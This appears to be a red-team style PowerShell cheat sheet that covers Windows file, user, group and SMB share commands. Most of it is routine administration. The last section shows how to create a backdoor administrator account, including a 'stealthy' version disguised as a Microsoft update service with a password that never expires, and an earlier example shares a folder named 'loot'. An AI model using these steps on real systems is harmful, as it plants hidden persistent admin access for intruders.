- - -
# 1. `Get-ChildItem` (Find a file)

```powershell
# Syntax
Get-ChildItem -Path [path] -Recurse -Filter [filename]

#  Get-ChildItem (like `ls`)
# -Recurse: include subdirectories
# -Filter: matches specific filenames
# -ErrorAction SilentlyContinue: suppresses access/permission errors
Get-ChildItem -Path C:\ -Recurse -Filter report.txt -ErrorAction SilentlyContinue
```

- - -
# 2. `Get-Content` (Read a file)

```powershell
# Syntax
Get-Content [file]

Get-Content C:\Users\John\report.txt
```

- - -
# 3. `New-Item` (Create a file)

```powershell
# Syntax
# -Path: full file path to create
# -ItemType File: create a file (vs Directory, SymbolicLink, etc.)
New-Item -Path [file] -ItemType File

New-Item -Path C:\Users\John\newfile.txt -ItemType File
```

- - -
# 4. `icacls` (Change file permissions) — same for CLI

```powershell
# Syntax
# /grant USER:PERM — grant permissions
#   F  = Full control
#   M  = Modify
#   RX = Read & execute
#   R  = Read
#   W  = Write
icacls [file] /grant [user]:[permission]

icacls C:\Users\John\newfile.txt /grant John:F
```

- - -
# 5. `Get-LocalUser` (List Users)

```powershell
Get-LocalUser
```

- - -
# 6. `Get-LocalGroup` (List Groups)

```powershell
Get-LocalGroup
```

- - -
# 7. `Get-SmbShare` (List Shares)

```powershell
Get-SmbShare
```

- - -
# 8. `New-SmbShare` (Create a Share)

```powershell
# Syntax
# -Name: share name clients will see
# -Path: local folder to share
# -FullAccess: principals granted full access
New-SmbShare -Name [sharename] -Path [path] -FullAccess [user]

# Create the folder for it first
New-Item -ItemType Directory -Path "C:\loot"

New-SmbShare -Name MyDocs -Path "C:\loot" -FullAccess John
```

- - -
# 9. `New-LocalGroup` (Create a Group)

```powershell
# Syntax
# -Name: local group name to create
New-LocalGroup -Name [groupname]

New-LocalGroup -Name "Developers"
```

- - -
# 10. `New-LocalUser` (Create a User)

```powershell
# Syntax
# -Name: local username
# -Password: SecureString; ConvertTo-SecureString converts plaintext
#   -AsPlainText: treat provided password as plaintext
#   -Force: allow plaintext conversion (required with -AsPlainText)
New-LocalUser -Name [username] -Password (ConvertTo-SecureString "[password]" -AsPlainText -Force)

# Example
New-LocalUser -Name "jackhunter" -Password (ConvertTo-SecureString "P@ssw0rd" -AsPlainText -Force)
```

- - -
# 11. `Add-LocalGroupMember` (Add User to Group)

```powershell
# Syntax
# -Group: target local group
# -Member: user (or group) to add
Add-LocalGroupMember -Group ["group name"] -Member ["user to add"]

Add-LocalGroupMember -Group "Devs" -Member "alice"
```

- - -
# 12. Make new admin in Windows

```powershell
# Basic
New-LocalUser -Name "backdooruser" -Password (ConvertTo-SecureString "Str0ngP@ss" -AsPlainText -Force)
Add-LocalGroupMember -Group "Administrators" -Member "backdooruser"

# Stealthy
# Creates an obfuscated user called "UpdSrv" with password
# Sets the “full name” shown in GUI tools — looks benign/system-y
# Description that shows up in user listings — legit-sounding to avoid suspicion
# Escalates user to the admin group
# Sets the password to never expire (avoids lockouts/policy rotations)
New-LocalUser -Name "UpdSrv" -Password (ConvertTo-SecureString "N3tWrk$upd" -AsPlainText -Force) -FullName "Update Service" -Description "Microsoft Network Services"
Add-LocalGroupMember -Group "Administrators" -Member "UpdSrv"
Set-LocalUser -Name "UpdSrv" -PasswordNeverExpires $true
```

- - -
